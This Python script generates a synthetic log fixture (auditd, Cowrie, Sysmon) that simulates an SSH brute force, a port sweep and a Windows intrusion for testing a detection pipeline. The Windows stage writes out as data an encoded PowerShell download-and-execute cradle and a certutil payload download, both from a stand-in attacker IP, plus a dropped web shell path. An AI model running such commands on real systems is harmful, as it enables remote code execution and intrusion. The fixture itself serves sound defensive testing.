"""Generate the deterministic attack fixture used by the demo and the tests.

Produces data/fixtures/events.jsonl in three mixed formats so the parsers are
actually exercised:
  * auditd  key=value text lines
  * cowrie  newline-delimited JSON
  * sysmon  JSON exports

The scenario is a three-stage intrusion from two source IPs against a Linux
host and a Windows host, plus benign background noise.
"""

from __future__ import annotations

import base64
import json
from datetime import datetime, timedelta, timezone
from pathlib import Path

from .config import FIXTURE_DIR

START = datetime(2026, 11, 30, 10, 0, 0, tzinfo=timezone.utc)
ATTACKER_SSH = "10.0.0.66"
ATTACKER_SCAN = "10.0.0.77"
ADMIN_IP = "10.0.0.10"
LINUX_MAC = "00:50:56:3C:7B:11"
WINDOWS_MAC = "00:50:56:9A:1D:42"
HONEYPOT_MAC = "08:00:27:AA:31:07"


def _ts(delta_seconds: int) -> str:
    return (START + timedelta(seconds=delta_seconds)).isoformat()


def _auditd(ts: str, rec_type: str, res: str, user: str, addr: str) -> str:
    return (
        f'type={rec_type} msg=audit({ts}): pid=2314 uid=0 auid=0 '
        f'acct="{user}" exe="/usr/sbin/sshd" addr={addr} res={res} '
        f'mac={LINUX_MAC} hostname=linux-lab key="sshd"'
    )


def _cowrie(delta: int, eventid: str, **extra) -> str:
    payload = {
        "eventid": eventid,
        "timestamp": _ts(delta),
        "sensor": "honeypot-01",
        "mac": HONEYPOT_MAC,
        "src_ip": extra.pop("src_ip", ATTACKER_SCAN),
        "dst_port": extra.pop("dst_port", 22),
        **extra,
    }
    return json.dumps(payload)


def _sysmon(delta: int, event_id: int, **fields) -> str:
    payload = {"EventID": event_id, "UtcTime": _ts(delta), "Computer": "WIN-DESK",
               "MacAddress": WINDOWS_MAC, **fields}
    return json.dumps(payload)


def build_lines() -> list[str]:
    lines: list[str] = []

    # --- benign background -------------------------------------------------
    for minute in (1, 4, 9, 14, 19):
        lines.append(_auditd(_ts(minute * 60), "USER_LOGIN", "success", "alice", ADMIN_IP))
    lines.append(_sysmon(300, 1, Image=r"C:\Windows\System32\notepad.exe",
                         ParentImage=r"C:\Windows\explorer.exe", User="WIN-DESK\\analyst",
                         CommandLine="notepad.exe"))
    lines.append(_sysmon(420, 11, Image=r"C:\Windows\System32\notepad.exe",
                         TargetFilename=r"C:\Users\analyst\notes.txt"))
    lines.append(_cowrie(360, "cowrie.session.connect", src_ip="203.0.113.9", dst_port=2222))

    # --- stage 1: SSH brute force (10:05:00 - 10:05:54) -------------------
    for i in range(10):
        lines.append(_auditd(_ts(300 + i * 6), "USER_AUTH", "failed", "root", ATTACKER_SSH))
    # successful login 15s after the burst ends
    lines.append(_auditd(_ts(369), "USER_LOGIN", "success", "root", ATTACKER_SSH))

    # --- stage 2: honeypot port sweep (10:06:30 - 10:06:54) ---------------
    lines.append(_cowrie(390, "cowrie.session.connect", dst_port=2222))
    for i, port in enumerate(range(21, 46)):  # 25 distinct ports
        lines.append(_cowrie(391 + i, "cowrie.session.connect", dst_port=port))

    # --- stage 3: Windows intrusion (10:07:00 - 10:07:25) -----------------
    encoded = base64.b64encode(
        b"IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.66/a.ps1')"
    ).decode()
    lines.append(_sysmon(420, 1,
                         Image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                         ParentImage=r"C:\Windows\System32\cmd.exe",
                         User="WIN-DESK\\svc_web",
                         CommandLine=f"powershell.exe -nop -w hidden -enc {encoded}"))
    lines.append(_sysmon(430, 1,
                         Image=r"C:\Windows\System32\certutil.exe",
                         ParentImage=r"C:\Windows\System32\cmd.exe",
                         User="WIN-DESK\\svc_web",
                         CommandLine="certutil.exe -urlcache -split -f http://10.0.0.66/p.exe C:\\Temp\\p.exe"))
    lines.append(_sysmon(445, 11,
                         Image=r"C:\Windows\System32\inetsrv\w3wp.exe",
                         User="IIS APPPOOL\\DefaultAppPool",
                         ParentImage=r"C:\Windows\System32\inetsrv\w3wp.exe",
                         TargetFilename=r"C:\inetpub\wwwroot\shell.aspx"))

    return lines


def main() -> int:
    FIXTURE_DIR.mkdir(parents=True, exist_ok=True)
    target = FIXTURE_DIR / "events.jsonl"
    lines = build_lines()
    target.write_text("\n".join(lines) + "\n", encoding="utf-8")
    from .devices import seed_devices

    seed_devices()
    print(f"wrote {len(lines)} events to {target}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
